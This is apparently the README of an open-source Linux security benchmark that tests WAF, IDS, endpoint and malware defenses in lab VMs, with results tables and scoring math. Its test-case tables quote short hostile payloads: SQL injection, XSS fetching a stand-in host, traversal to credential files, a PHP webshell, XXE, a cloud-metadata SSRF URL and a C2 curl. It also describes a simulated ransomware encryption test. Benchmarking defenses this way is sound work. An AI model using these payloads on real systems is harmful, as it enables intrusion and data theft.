<div align="center">

<img width="536" height="324" alt="REDHARD_logo_transparent" src="https://github.com/user-attachments/assets/6f1f2848-7c47-44f1-8519-e9dc34689921" />



# VGT HardRed (`RedHard`)
### Full-Stack Linux Security Benchmark, 4-Axis Evaluation Engine & Multi-Domain Telemetry Harness

[![License](https://img.shields.io/badge/License-AGPL--3.0--only-blue?style=for-the-badge)](LICENSE)
[![Third-Party](https://img.shields.io/badge/Third--Party-OSI_Upstream_Suites-0A7E8C?style=for-the-badge)](THIRD_PARTY_NOTICES.md)
[![Version](https://img.shields.io/badge/Version-1.4.0-orange?style=for-the-badge)](CHANGELOG.md)
[![Status](https://img.shields.io/badge/Status-Open_Benchmark_Suite-blueviolet?style=for-the-badge)](#-experimental-benchmark-disclaimer)
[![Python Tests](https://img.shields.io/badge/pytest-42_passed-success?style=for-the-badge)](#-64-run-unit--security-boundary-tests)
[![Go Probes](https://img.shields.io/badge/Go_Probes-go_test_pass-00ADD8?style=for-the-badge&logo=go)](#-64-run-unit--security-boundary-tests)
[![Target](https://img.shields.io/badge/Target-Linux_x86__64_(Kernel_6.x%2F7.x)-lightgrey?style=for-the-badge&logo=linux)](#-dual-plane-isolation-architecture)
[![Orchestrator](https://img.shields.io/badge/Orchestrator-Python_3.11%2B_(Zero--Dep)-3776AB?style=for-the-badge&logo=python)](#-quick-start--installation)
[![Probes](https://img.shields.io/badge/Probes-Go_1.22%2B_Static_Binaries-00ADD8?style=for-the-badge&logo=go)](#-the-6-evaluation-domains--49-core-test-cases)
[![Standards](https://img.shields.io/badge/Exports-OCSF_1.9.0_%7C_SARIF_2.1.0_%7C_ATT%26CK_v15-gold?style=for-the-badge)](#-standardized-forensic--audit-exports)
[![Governance](https://img.shields.io/badge/FP_Gates-AMTSO_%2F_WCP_Compliant-success?style=for-the-badge&logo=shield)](#-the-4-axis-mathematical-scoring-model--fp-gates)
[![VGT](https://img.shields.io/badge/VGT-VisionGaiaTechnology-cyan?style=for-the-badge)](https://visiongaiatechnology.de)

**WAF & APPSEC · NETWORK IDS & XDP · KERNEL & ENDPOINT XDR · RANSOMWARE PRE-KILL CONTAINMENT · MALWARE & ARCHIVES · COMPLIANCE & OVERHEAD**

<br />

🌐 **Languages / Sprachen / Языки / 语言:**  
**English** · [Deutsch](README.de.md) · [Русский](README.ru.md) · [中文 (简体)](README.zh.md)

</div>

---

## ⚠️ Experimental Benchmark Disclaimer

> [!IMPORTANT]
> **Experimental Meta-Benchmark & Combined Verification Suite:**  
> **VGT HardRed (`RedHard`)** is an experimental, open-source security benchmark orchestration suite developed by **Vision Gaia Technology (VGT)**. It combines established, audited open-source testing frameworks (**Wallarm GoTestWAF**, **OWASP CRS go-ftw**, **CNCF Falco `event-generator`**, **Red Canary Atomic Red Team**, **CISOfy Lynis**, **ClamAV testfiles**, **Sysbench**, and **FIO**) with deterministic first-party Go kernel, ransomware, and network probes (`hardred-probe`, `hardred-netbench`) into a unified, snapshot-isolated evaluation pipeline.  
>
> **Authorized Lab Use Only:** Although all endpoint probes enforce strict fail-closed path jailing (`/tmp/hardred-sandbox` and `/dev/shm/hardred-sandbox`), this suite executes live application exploits, brute-force bursts, kernel syscall stimuli, and in-place AES-256 file encryption inside the target sandbox. Execute it **exclusively** against isolated virtual machines and laboratory networks that you own or are explicitly authorized to test.
>
> **Disclosure & Neutrality Notice:** VGT HardRed is **Vision Gaia Technology's own benchmark orchestration suite**, not an independent third-party certification. No external security audit of the harness has been performed. All scoring formulas, weights, and runner code are open under `AGPL-3.0-only` so third parties can inspect, challenge, or run their own **BYOW (Bring Your Own Workload)** evaluations.

---

## 01 · Quick Navigation

| Section | Focus | Link |
|---|---|---|
| **1 · Executive Overview** | Why HardRed exists & what `v1.4.0` adds | [Overview](#-1-executive-overview--why-vgt-hardred-exists) |
| **2 · Private `ARES` Policy** | Why `ARES` stays private & researcher access | [Private Policy](#-what-about-ares--responsible-access-policy) |
| **3 · Benchmark Results (`6.4.3`)** | `HardRed 6.4.3` (`n=3` / `n=1` baselines) & `403`-only `GoTestWAF` | [Results](#-vgt-hardred-643-benchmark--gotestwaf-403-only) |
| **4 · Dual-Plane Isolation** | Control-plane vs. attack-plane & snapshot resets | [Architecture](#-2-dual-plane-isolation-architecture) |
| **5 · Evaluation Domains** | `S01`–`S15` deterministic probes & upstream suites | [Domains](#-the-6-evaluation-domains--49-core-test-cases) |
| **6 · Scoring & Regimes** | 4-axis math, Regime A/B/C & FP gates | [Scoring](#-the-4-axis-mathematical-scoring-model--fp-gates) |
| **7 · Quick Start & Tests** | Bootstrap, VM run, `pytest` (`42 passed`) & `go test` | [Quick Start](#-6-quick-start--installation) |
| **8 · Exports & Structure** | OCSF `1.9.0`, SARIF `2.1.0`, ATT&CK, `LICENSE` & `SECURITY.md` | [Exports](#-7-standardized-forensic--audit-exports) |

---

## 1. Executive Overview — Why VGT HardRed Exists

Evaluating Linux security software in the real world is historically fragmented:
- **Web Application Firewalls (WAFs)** are tested in isolation with HTTP payload runners (`GoTestWAF`, `go-ftw`), ignoring host resource overhead or whether a single false positive triggers an IP-wide firewall lockout.
- **Endpoint Detection & Response (EDR/XDR) and Kernel LSMs** are tested with individual MITRE ATT&CK scripts (`Atomic Red Team`, `Falco event-generator`) that check whether a log line appeared, without measuring **Prevention vs. Detection**, **Time-to-First-Alert (TTFA)**, or **Pre-Kill Ransomware Damage** (how many files were encrypted before the process tree was frozen or terminated).
- **Network IDS / IPS & Bouncers** are rarely evaluated alongside endpoint and L7 defenses under identical kernel conditions, nor checked for cross-domain false-positive cascades.
- **Compliance & Performance** (`Lynis`, `sysbench`, `fio`, HTTP `p95`/`p99` latency, daemon RSS/CPU) are measured in separate benchmarks disconnected from active attack mitigation.

**VGT HardRed (`RedHard`)** unifies all six layers into a **single, vendor-neutral, snapshot-restored benchmark harness**. Every security system under test (`SUT`) faces the exact same OS image, kernel, web stack, attack vectors, benign false-positive controls, and hardware workload.

> **Version `1.4.0` Public Standard Release:** Backports all non-ARES, non-Anti-Spyware improvements from internal benchmarking: strict **`403`-only GoTestWAF** with separate TP/TN phases (`0` × `429` masking), **Regime A/B/C** sensitivity scoring (`Scope %` and `In-Scope Eff.`), **`perf_runner` warm-up, median & CPU-governor telemetry**, and VirtualBox snapshot hardening across all `S01`–`S15` standard domains.

---

## 🔒 What About `ARES` & `Anti-Spyware S16–S21`? — Responsible Access Policy

Internal **VGT HardRed** also includes two sensitive modules that are **deliberately excluded from this public repository**:

- **`Anti-Spyware & Anti-Rootkit Module (S16–S21)`:** Evaluates kernel/eBPF extension & hidden LKM resilience (`S16`), seed-varied `io_uring` SQPOLL/batching evasion (`S17`), credential & process memory dumping (`S18`), `/proc` cross-view discrepancy (`S19`), sensor/evidence integrity (`S20`), `<10 ms` short-lived process evasion & `argv[0]` masquerading, and `S21` low-and-slow silent spyware.
- **`REDHARD ARES`:** Multi-seed adaptive adversary orchestration across Design Resilience (`R1`–`R12`), Runtime Resilience, Adaptive Adversarial Resilience, Self-Protection, and live source-code citation verification (`E1`).

> [!WARNING]
> **Why `ARES` & `Anti-Spyware S16–S21` Are Not Public:**  
> Unlike standard `S01`–`S15` probes, these modules contain kernel/eBPF trigger vectors, seed-varied `io_uring` SQPOLL/batching evasion, `<10 ms` short-lived process & `argv[0]` masquerading mechanics, `S21` low-and-slow silent spyware chains, credential/memory probes, and adaptive multi-stage offensive orchestration. Publishing them unrestrictedly on GitHub would create a high dual-use risk.

### How Vetted Security Researchers & Pentesters Can Request `ARES`
Security researchers, blue/red teams, and penetration testers with **verifiable reputation** can request vetted access to **`REDHARD ARES`** for defensive testing and independent verification:
- **GitHub Issue:** Open a brief access inquiry via **[GitHub Issues](https://github.com/visiongaiatechnology/redhard/issues)** (do not post private identity documents or secrets publicly — we will coordinate a confidential channel), **or**
- **Encrypted Contact Form:** Write directly via **[https://visiongaiatechnology.de](https://visiongaiatechnology.de)**.

---

## 📊 VGT HardRed `6.4.3` Benchmark & `GoTestWAF` (`403`-Only)

Evaluated on clean snapshot-isolated **Ubuntu 24.04 (Linux HWE 7.0, 4 vCPU, 4 GiB RAM, NGINX + PHP 8.3-FPM)** target VMs combining **Wallarm GoTestWAF**, **OWASP CRS `go-ftw`**, **CNCF Falco `event-generator`**, **Red Canary Atomic Red Team**, **CISOfy Lynis**, **ClamAV testfiles**, **Sysbench**, **FIO**, and deterministic Go probes.

- **Sample Sizes (`n=3` vs. `n=1`):** Active stacks below ran **`3×` independent snapshot-restored passes** (`μ ± σ`). **`SafeLine CE 9.4.7`** (#2) and **`Baseline Ubuntu 24.04`** are unchanged **`2026-12-06` single-run baselines (`n=1`)** and are **not** statistically comparable for final ranking claims (`n=3` itself is a compact operational sample).
- **Raw `6.4.3` Benchmark Artifacts:** [`benchmarks/vgt-hardred-6.4.3/FINAL_HARDRED_AND_GOTESTWAF_6.4.3.md`](benchmarks/vgt-hardred-6.4.3/FINAL_HARDRED_AND_GOTESTWAF_6.4.3.md) & [`benchmarks/vgt-hardred-6.4.3/summary.json`](benchmarks/vgt-hardred-6.4.3/summary.json).
- **Historical Archive:** Initial `v1.0.1` (`GeDefense 6.2.0`) artifacts remain archived under [`first-run-benachmarks/`](https://github.com/visiongaiatechnology/redhard/tree/main/first-run-benachmarks).

### Overall 7-System Ranking (`HardRed 6.4.3`)

| Rank | Contender | Stack Version | Runs | Scope | In-Scope Eff. | Overall (`μ ± σ`) | A1: Eff. | A2: FP | A3: Lat. | A4: Load | RPS | p95 (ms) | RSS (MiB) | Gate |
|---:|---|---|---:|---:|---:|---:|---:|---:|---:|---:|---:|---:|---:|---|
| **1** | **GeDefense Linux** | `6.4.3 (1215b30, Hybrid-PQC)` | `n=3` | `100.0%` | **`92.46`** | **`92.00 ± 1.40`** | **`92.46`** | **`100.00`** | **`87.44`** | `86.04` | `454.9` | `30.25` | `70.9` | **`PASS`** |
| 2 | **SafeLine CE** *(baseline `2026-12-06`)* | `SafeLine CE 9.4.7` *(unchanged)* | `n=1` | `45.5%` | `56.79` | `50.41` | `35.78` | `100.00` | `27.69` | `58.50` | `381.9` | `37.94` | `967.1` | `PASS` |
| 3 | **Wazuh** | `Wazuh v4.14.11 + auditd 3.1.2` | `n=3` | `81.8%` | `22.83` | `49.33 ± 0.30` | `22.83` | `100.00` | `20.29` | `100.00` | `269.0` | `67.72` | `57.7` | `PASS` |
| 4 | **OSS + SafeLine** | `SafeLine 9.4.7 + Suricata 8.0.8 + Tetragon 1.8.0 + ClamAV 1.5.5 + Fail2Ban 1.0.2` | `n=3` | `90.9%` | `37.58` | `49.21 ± 0.03` | `37.58` | `57.14` | `29.35` | `100.00` | `262.5` | `54.23` | `2518.3` | `PASS` |
| 5 | **OSS-Stack** | `ModSecurity 3.0.12 (CRS 3.3.5) + Suricata 8.0.8 + Tetragon 1.8.0 + ClamAV 1.5.5 + Fail2Ban 1.0.2` | `n=3` | `90.9%` | `31.64` | `47.28 ± 0.04` | `31.64` | `57.14` | `33.10` | `100.00` | `270.8` | `48.98` | `1487.8` | `FAIL` |
| Ref | **Baseline** *(baseline `2026-12-06`)* | `Ubuntu 24.04 + Nginx 1.24.0` *(unchanged)* | `n=1` | `100.0%` | `17.20` | `46.01` | `17.20` | `100.00` | `16.37` | `100.00` | `462.2` | `24.30` | `35.4` | `CONDITIONAL` |
| 6 | **CrowdSec** | `CrowdSec v1.8.3 + Firewall-Bouncer 0.0.38 + Nginx-Bouncer 1.2.2` | `n=3` | `36.4%` | `22.06` | `41.32 ± 0.00` | `14.05` | `100.00` | `0.00` | `100.00` | `598.1` | `22.18` | `240.8` | `PASS` |

### Dedicated `GoTestWAF` (`403`-Only, `0` × `429` Artifacts)

*Separate TP/TN processes with state resets in between and `--blockStatusCodes 403` (`rate_limited_total = 0` across all contenders).*

| System | Overall TP | API Security | Application Security | False Positives (TN) |
|---|---:|---:|---:|---:|
| **GeDefense `6.4.3`** | **`607 / 675` (`89.93%`)** | **`14 / 14` (`100.0%`)** | **`593 / 657` (`90.3%`)** | **`0 / 141` (`0.00%`)** |
| **OSS + SafeLine `9.4.7`** | `359 / 675` (`53.19%`) | `6 / 13` (`46.2%`) | `353 / 650` (`54.3%`) | `0 / 141` (`0.00%`) |
| **OSS-Stack (`ModSecurity 3.0.12 / CRS 3.3.5`)** | `231 / 675` (`34.22%`) | `2 / 14` (`14.3%`) | `229 / 660` (`34.7%`) | `33 / 141` (`23.40%`) |
| **Wazuh `v4.14.11`** *(HIDS/SIEM)* | `0 / 675` (`0.00%`) | `0 / 12` | `0 / 660` | `0 / 141` (`0.00%`) |
| **CrowdSec `v1.8.3`** *(Log/IP-Bouncer)* | `0 / 675` (`0.00%`) | `0 / 12` | `0 / 660` | `0 / 141` (`0.00%`) |

> [!NOTE]
> **Methodology Transparency, `NOT_IN_SCOPE` & Calibration:**
> - **Role Fairness:** **Wazuh** (HIDS/SIEM) and **CrowdSec** (log/IP bouncer) are not inline L7 WAFs; `0` in GoTestWAF reflects their scope boundary, not a failure in their primary role.
> - **`In-Scope Eff.` vs. `A1`:** `In-Scope Eff.` divides the weighted score of **`IN_SCOPE` domains only** by the sum of their weights (`waf=0.20`, `netids=0.15`, `endpoint=0.28`, `antispyware=0.20`, `malware=0.07`, `compliance=0.10`), keeping `NOT_IN_SCOPE` excluded (e.g., SafeLine CE `4/6`, weight sum `0.52`: `29.53 / 0.52 = 56.79`; CrowdSec `3/6`, weight sum `0.45`: `22.06`). For `A1` in the composite table, `NOT_IN_SCOPE` domains receive the untreated Ubuntu baseline values (`endpoint=16.96`, `antispyware=7.50`, `malware=0.00`). Use `python -m vgt_hardred report --in-scope-headline` (Regime C) to score `A1` purely on `IN_SCOPE` domains.
> - **Calibration & Competitor Defaults:** GeDefense `6.4.3` L7 detectors were calibrated against the GoTestWAF corpus (no unseen hold-out WAF corpus in this run). Competitors ran with **out-of-the-box defaults**, including `modsecurity-crs 3.3.5-2` (PL1, no manual exclusions or CRS 4.x upgrade). Third-party **BYOW** replication is explicitly encouraged.

---



## 2. Dual-Plane Isolation Architecture

A common flaw in automated security benchmarks is **self-lockout**: as soon as an IPS, XDP filter, or firewall bouncer bans the attacker IP during a port scan or WAF test, the benchmark runner loses its SSH connection and cannot read telemetry or execute subsequent tests.

VGT HardRed solves this through strict **Dual-Plane Network Isolation** paired with **Hypervisor Snapshot Restoration**:

```mermaid
flowchart LR
    subgraph Host["Benchmark Host (Orchestrator)"]
        CLI["vgt_hardred CLI\n(Python 3.11+ Zero-Dep)"]
        NB["hardred-netbench\n(Go HTTP / SSH / Portscan)"]
        GTW["GoTestWAF / go-ftw\n(Upstream AppSec Corpora)"]
    end

    subgraph VM["Isolated Target Linux VM (SUT)"]
        subgraph CP["Control-Plane (eth0 / NAT 10.0.2.2)"]
            SSH["SSH Telemetry & Control\n127.0.0.1:2222 -> eth0:22"]
        end
        subgraph AP["Attack-Plane (eth1 / Host-Only 192.168.56.50)"]
            WEB["Nginx / PHP-FPM / TLS\n+ Active Security Stack (SUT)"]
        end
        subgraph SB["Fail-Closed Kernel & FS Sandboxes"]
            PR["hardred-probe (Go)\n/tmp/hardred-sandbox\n/dev/shm/hardred-sandbox"]
            TP["Falco event-generator\nAtomic Red Team / Lynis"]
        end
    end

    CLI -->|"Out-of-Band SSH Control\nCursor Capture & Metrics"| SSH
    CLI -->|"Pushes & Executes"| PR
    CLI -->|"Pushes & Executes"| TP
    NB -->|"Live Attack & Benign Traffic\nSource IP: 192.168.56.1"| WEB
    GTW -->|"675 Attack + 141 FP Payloads\nSource IP: 192.168.56.1"| WEB
```

1. **Control-Plane (`127.0.0.1:2222 -> eth0:22`, Source IP `10.0.2.2`):** Used exclusively for snapshot synchronization, deploying `hardred-probe`, capturing telemetry cursors before and after each test case, and collecting `/proc` RSS/CPU metrics.
2. **Attack-Plane (`192.168.56.1 -> eth1:192.168.56.50`):** Carries all hostile and benign network/HTTP probes. The attacker IP `192.168.56.1` is **never** allowlisted. Between individual WAF/NetIDS cases, the contender adapter explicitly clears temporary attacker IP bans via the Control-Plane so each test case starts from a known clean state.
3. **Cold Snapshot Reset Per Contender:** Before benchmarking any contender (`baseline`, `gedefense`, `wazuh`, `crowdsec`, or custom), `VMController.restore_snapshot()` powers down the VM, restores the contender's dedicated snapshot, boots the guest, and waits for SSH and service readiness.

---

## 3. The 6 Evaluation Domains & 49 Core Test Cases

VGT HardRed executes **49 deterministic core test cases** (**36 attack vectors** + **13 benign false-positive controls**) across five security domains, plus an automated **GoTestWAF corpus run (816 payloads)**, a **Lynis + Kernel LSM compliance audit**, and a **4-dimensional performance benchmark**.

### 3.1 Domain 1 — `hardred-waf` (Weight: `25 %` · 14 Attack + 8 Benign Cases + GoTestWAF)

| Case ID | Polarity | MITRE | Tool / Source | Verification Target |
| :--- | :---: | :---: | :--- | :--- |
| `WAF-BENIGN-01..08` | `benign` | `NONE` | `hardred-http-keepalive` | 8 legitimate HTTP/JSON/UTF-8 requests (including English prose with SQL keywords `"Please select a union contract..."` and math query `calc=(10+20)*3/2`). **Any block triggers a WAF Protection False Positive.** |
| `WAF-SQLI-01` | `attack` | `T1190` | `hardred-http` | Classic `UNION ALL SELECT NULL,user(),database()--` injection |
| `WAF-SQLI-02` | `attack` | `T1190` | `hardred-http` | Inline comment-obfuscated boolean tautology (`/?id=1/**/oR/**/1=1--`) |
| `WAF-SQLI-03` | `attack` | `T1190` | `hardred-http` | JSON body SQL authentication bypass (`{"user":"admin' OR '1'='1"}`) |
| `WAF-XSS-01` | `attack` | `T1059.007` | `hardred-http` | Reflected `<script>alert(document.cookie)</script>` |
| `WAF-XSS-02` | `attack` | `T1059.007` | `hardred-http` | Event-handler SVG XSS (`<svg/onload=fetch('//evil.invalid')>`) |
| `WAF-LFI-01` | `attack` | `T1083` | `hardred-http` | Dot-dot-slash traversal (`../../../../etc/passwd`) |
| `WAF-LFI-02` | `attack` | `T1083` | `hardred-http` | Double URL-encoded traversal (`..%252f..%252f..%252fetc%252fshadow`) |
| `WAF-RCE-01` | `attack` | `T1059.004` | `hardred-http` | OS command chaining via query string (`?cmd=;cat%20/etc/passwd%23`) |
| `WAF-RCE-02` | `attack` | `T1505.003` | `hardred-http` | Raw PHP webshell upload (`<?php system($_GET['cmd']); eval($_POST['x']); ?>`) |
| `WAF-SSTI-01` | `attack` | `T1190` | `hardred-http` | Polyglot Server-Side Template Injection (`{{7*7}}${7*7}<%=7*7%>`) |
| `WAF-XXE-01` | `attack` | `T1190` | `hardred-http` | XML External Entity `SYSTEM "file:///etc/passwd"` injection |
| `WAF-SSRF-01` | `attack` | `T1552.005` | `hardred-http` | Cloud metadata IMDS SSRF (`http://169.254.169.254/latest/meta-data/...`) |
| `WAF-SCAN-01` | `attack` | `T1595.002` | `hardred-http` | Sensitive file probe (`/.env`) with `User-Agent: sqlmap/1.8.4#stable` |
| `WAF-FAILOPEN-01` | `attack` | `T1190` | `hardred-http` | Oversized 780 KB request body padding with trailing PHP execution payload |

### 3.2 Domain 2 — `hardred-netids` (Weight: `20 %` · 4 Attack + 2 Benign Cases)

| Case ID | Polarity | MITRE | Tool / Source | Verification Target |
| :--- | :---: | :---: | :--- | :--- |
| `NET-BENIGN-01` | `benign` | `NONE` | `hardred-netbench` | Paced legitimate HTTP traffic (6 requests @ 250 ms intervals) |
| `NET-BENIGN-02` | `benign` | `NONE` | `urllib-tls` | 4 standard TLS 1.3 HTTPS handshakes and GET requests |
| `NET-BRUTE-HTTP-01` | `attack` | `T1110.001` | `hardred-netprobe` | Rapid 25-attempt HTTP POST credential spray against `/wp-login.php` |
| `NET-BRUTE-SSH-01` | `attack` | `T1110.001` | `hardred-netbench` | 18-attempt SSH failed authentication burst (measures exact attempt index of IP drop) |
| `NET-VELOCITY-01` | `attack` | `T1499.002` | `hardred-netbench` | High-concurrency HTTP flood (240 requests across 28 concurrent workers) |
| `NET-PORTSCAN-01` | `attack` | `T1046` | `hardred-netbench` | 16-port TCP connect sweep across closed and open ports (`21..9200`) + post-scan ban check |

### 3.3 Domain 3 — `hardred-endpoint` (Weight: `35 %` · 15 Attack + 2 Benign Cases)

| Case ID | Polarity | MITRE | Tool / Source | Verification Target |
| :--- | :---: | :---: | :--- | :--- |
| `EP-BENIGN-01` | `benign` | `NONE` | `system-admin` | Benign admin maintenance (`dpkg-query`, `/etc/os-release` read, `tar.gz` backup, `sha256`). **0 % false-block tolerance.** |
| `EP-BENIGN-02` | `benign` | `NONE` | `bash+python3` | Standard administrative process pipeline verifying `/etc/nginx` directory |
| `EP-FILELESS-MEMFD-01` | `attack` | `T1620` | `hardred-probe` | Anonymous fileless execution via `memfd_create` + `execve("/proc/self/fd/<fd>")` |
| `EP-SHM-EXEC-01` | `attack` | `T1059.004` | `hardred-probe` | Dropper script staged and executed from `tmpfs` (`/dev/shm/hardred-sandbox`) |
| `EP-TMP-ELF-01` | `attack` | `T1204.002` | `hardred-probe` | Unverified binary copied into `/tmp/hardred-sandbox/tmpexec` and executed |
| `EP-LPE-KERNEL-01` | `attack` | `T1068` | `hardred-probe` | Exotic kernel socket creation (`IPPROTO_SCTP`, `IPPROTO_DCCP`, `AF_PACKET`), `ptrace`, `/etc/shadow` read |
| `EP-RANSOM-AES-01` | `attack` | `T1486` | `hardred-probe` | **In-place AES-256-GCM encryption of 120 realistic files** (measures Shannon entropy jump `~4.8 -> ~8.0`, TTFA, and exact `damaged / 120` pre-kill ratio) |
| `EP-RANSOM-STORM-01` | `attack` | `T1485` | `hardred-probe` | **600-file rapid rename & wipe storm** in 50-file batches (`damaged / 600` pre-kill ratio) |
| `EP-LINEAGE-CHILD-01` | `attack` | `T1059` | `hardred-probe` | Parent process spawns child worker conducting 60-file AES-256 burst (verifies process-tree / PGID kill resilience) |
| `EP-C2-EGRESS-01` | `attack` | `T1071.001` | `styx-cgroup-curl` | Outbound C2 connection (`curl http://1.1.1.1/`) launched from inside the active `php8.3-fpm.service` cgroup |
| `EP-FALCO-01..03` | `attack` | `T1003` / `T1036` / `T1055` | `falco-event-generator` | Real kernel syscalls: `ReadSensitiveFileUntrusted`, `CreateSymlinkOverSensitiveFiles`, `PtraceAntiDebugAttempt` |
| `EP-ART-T1087..T1548` | `attack` | `T1087` / `T1059` / `T1053` / `T1548` | `atomic-red-team` | Curated Linux Atomic TTPs: account discovery, base64 shell pipe, crontab persistence staging, SUID enumeration |

### 3.4 Domain 4 — `hardred-malware` (Weight: `10 %` · 3 Attack + 1 Benign Cases)

| Case ID | Polarity | MITRE | Tool / Source | Verification Target |
| :--- | :---: | :---: | :--- | :--- |
| `MAL-BENIGN-01` | `benign` | `NONE` | `hardred-malware` | Clean JSON manifest and minified JS bundle written to sandbox |
| `MAL-EICAR-DISK-01` | `attack` | `T1027` | `eicar-standard` | On-disk EICAR payload drop + check for real-time alert and automatic file quarantine |
| `MAL-EICAR-HTTP-01` | `attack` | `T1105` | `eicar-http` | Inline HTTP `POST` binary EICAR upload through the web/WAF stack |
| `MAL-NESTED-ARCHIVE-01` | `attack` | `T1027.002` | `clamav-testfiles` | 8-layer nested ZIP recursion wrapper + `clam.bz2.zip` archive inspection |

### 3.5 Domains 5 & 6 — `hardred-compliance` (`10 %`) & `hardred-perf` (`Axis 4`)
- **`hardred-compliance`:** Runs `Lynis 3.1.8` (`./lynis audit system --quick --no-colors`) to extract the host `Hardening Index`, warning count, and suggestion count, combined with active Linux Security Modules from `/sys/kernel/security/lsm`.
- **`hardred-perf`:** Executes `hardred-netbench http-bench` (concurrency 16, 4,000 requests -> `RPS`, `p50`, `p95`, `p99`), `sysbench cpu run`, `fio` random-write with `fsync=1`, and samples the resident set size (`RSS MiB`) and CPU utilization (`%`) of all active security daemon processes.

---

## 4. The 4-Axis Mathematical Scoring Model & FP Gates

Implemented in [vgt_hardred/scoring.py](vgt_hardred/scoring.py), the scoring engine enforces strict separation between **passive detection** and **active prevention**:

1. **Per-Domain Score (`0–100`):**
   $$\text{DomainScore} = 100 \times \left( 0.30 \cdot \text{TPR}_{\text{det}} + 0.45 \cdot \text{TPR}_{\text{prev}} + 0.15 \cdot \text{BalancedAcc} + 0.10 \cdot \frac{\text{ContextMaturity}}{3.0} \right)$$
   where **Context Maturity** is scored deterministically per alert in [vgt_hardred/adapters/base.py](vgt_hardred/adapters/base.py):
   - `0` = Blind (no alert)
   - `1` = Generic counter or IP notice without rich attributes
   - `2` = Rich telemetry (≥ 2 attributes among `pid`, `exe`, `process`, `uri`, `src_ip`, `rule_id`, `target`, `cmdline`)
   - `3` = Causal correlation, process lineage (`ppid`/`lineage`), attack-story DAG, or cryptographic evidence hash

2. **Axis 1 — Weighted Security Efficacy (`45 %` of Overall):**
   $$\text{Axis}_1 = 0.35 \cdot S_{\text{endpoint}} + 0.25 \cdot S_{\text{waf}} + 0.20 \cdot S_{\text{netids}} + 0.10 \cdot S_{\text{malware}} + 0.10 \cdot S_{\text{compliance}}$$

3. **Axis 2 — False-Positive Resilience & AMTSO/WCP Gates (`20 %` of Overall):**
   $$\text{Axis}_2 = \max\left(0,\; 100 - \left(200 \cdot \text{FPR}_{\text{det,all}} + 600 \cdot \text{FPR}_{\text{prot,all}}\right)\right)$$
   - **`Gate: FAIL`** if Endpoint Protection FPR $> 0.0\%$ (any blocked admin control) **or** WAF Protection FPR $> 1.0\%$.
   - **`Gate: CONDITIONAL`** if Endpoint or WAF Detection FPR $> 5.0\%$, or for the unprotected baseline reference.
   - **`Gate: PASS`** when all protection and detection false-positive thresholds are satisfied.

4. **Axis 3 — Reaction Latency (TTFA) & Pre-Kill Damage Containment (`20 %` of Overall):**
   $$\text{Axis}_3 = 0.55 \cdot \text{Score}_{\text{TTFA}} + 0.45 \cdot \left(1 - \overline{\text{DamageRatio}}\right) \times 100$$
   - $\text{Score}_{\text{TTFA}}$ uses a logarithmic decay curve ($100$ at $\le 50\text{ ms}$, $100 - 24 \cdot \log_{10}(\text{TTFA}_{\text{ms}}/50)$ above $50\text{ ms}$) scaled by detection coverage.
   - $\overline{\text{DamageRatio}}$ averages `damaged_files / total_files` across `EP-RANSOM-AES-01` (`120`), `EP-RANSOM-STORM-01` (`600`), and `EP-LINEAGE-CHILD-01` (`60`). A security product that detects ransomware after all `120/120` files are encrypted receives `0` containment points on that test.

5. **Axis 4 — Operational Overhead & Stability vs. Baseline (`15 %` of Overall):**
   Deducts bounded penalties for HTTP `p95` latency inflation (up to `35` pts), `fio` IOPS degradation (up to `15` pts), daemon RSS memory footprint (`18` pts per GiB, up to `30` pts), and daemon CPU load (up to `20` pts).

---

## 5. How to Independently Benchmark Any Linux Security System

VGT HardRed is built around a clean, vendor-agnostic **`ContenderAdapter` protocol** ([vgt_hardred/adapters/base.py](vgt_hardred/adapters/base.py)). Out of the box, the repository includes four adapters:
- `baseline`: Clean Linux WebStack reference ([vgt_hardred/adapters/baseline.py](vgt_hardred/adapters/baseline.py))
- `gedefense`: GeDefense Linux Security Fabric ([vgt_hardred/adapters/gedefense.py](vgt_hardred/adapters/gedefense.py))
- `wazuh`: Wazuh Manager/Agent + Active Response + Auditd ([vgt_hardred/adapters/wazuh.py](vgt_hardred/adapters/wazuh.py))
- `crowdsec`: CrowdSec Security Engine + Firewall & Nginx AppSec Bouncers ([vgt_hardred/adapters/crowdsec.py](vgt_hardred/adapters/crowdsec.py))

### Adding a New Security System (e.g., Falco, Tetragon, ModSecurity/Coraza, OSSEC)

1. **Prepare a Clean VM Snapshot:**
   Install your security product on the target Linux VM, configure its ruleset to the desired production/maximum profile, ensure the Control-Plane source IP (`10.0.2.2`) can reach SSH, and take a VirtualBox snapshot (e.g., `06-falco-max`).
2. **Implement the 5-Method `ContenderAdapter` Interface in `vgt_hardred/adapters/<name>.py`:**
   ```python
   from vgt_hardred.adapters.base import AdapterCursor, TelemetryVerdict, compute_context_maturity
   from vgt_hardred.models import GroundTruthCase
   from vgt_hardred.vm_control import VMController

   class CustomSecurityAdapter:
       contender_id = "custom_sec"

       def __init__(self, vm: VMController) -> None:
           self.vm = vm

       def service_names(self) -> list[str]:
           return ["custom-sec-daemon"]

       def prepare(self) -> None:
           self.vm.ensure_sandboxes()

       def clear_attacker_blocks(self) -> None:
           # Clear temporary bans of self.vm.cfg.attacker_source_ip between test cases
           self.vm.ssh(f"sudo custom-cli unban {self.vm.cfg.attacker_source_ip} || true")

       def capture_cursor(self) -> AdapterCursor:
           # Record log byte offset or API event counter before the test case starts
           _, out, _ = self.vm.ssh("sudo stat -c %s /var/log/custom-sec/alerts.json || echo 0")
           return AdapterCursor(captured_utc="", state={"offset": int(out.strip() or 0)})

       def collect_since(self, cursor: AdapterCursor, case: GroundTruthCase, started_utc: str, settle_sec: float = 1.5) -> TelemetryVerdict:
           # Read new JSON alerts emitted since cursor.state["offset"], compute TTFA and context maturity
           ...
   ```
3. **Register the Contender in [configs/targets.json](configs/targets.json) and [vgt_hardred/cli.py](vgt_hardred/cli.py)** and run the suite.

---

## 6. Quick Start & Installation

### 6.1 Prerequisites
- **Host OS:** Windows 10/11 or Linux x86_64 with **Python 3.11+**, **Go 1.22+**, **Git**, **OpenSSH Client** (`ssh`, `scp`), and **Oracle VirtualBox** (`VBoxManage`) or KVM/SSH target.
- **Target VM:** Ubuntu 24.04 LTS (HWE Kernel `6.8+` or `7.0+`), Nginx + PHP-FPM on `eth1` (`192.168.56.50`), SSH on `eth0` (`127.0.0.1:2222`), `sysbench` and `fio` installed.

### 6.2 Bootstrap First-Party Go Probes & Pinned Upstream Suites
```bash
git clone https://github.com/visiongaiatechnology/redhard.git
cd redhard

# Compile static Go probes (probes/bin/*) and fetch/compile pinned third-party suites (third_party/*)
python scripts/bootstrap_third_party.py

# Or compile only the first-party Go probes without cloning third-party repositories:
python scripts/bootstrap_third_party.py --probes-only
```

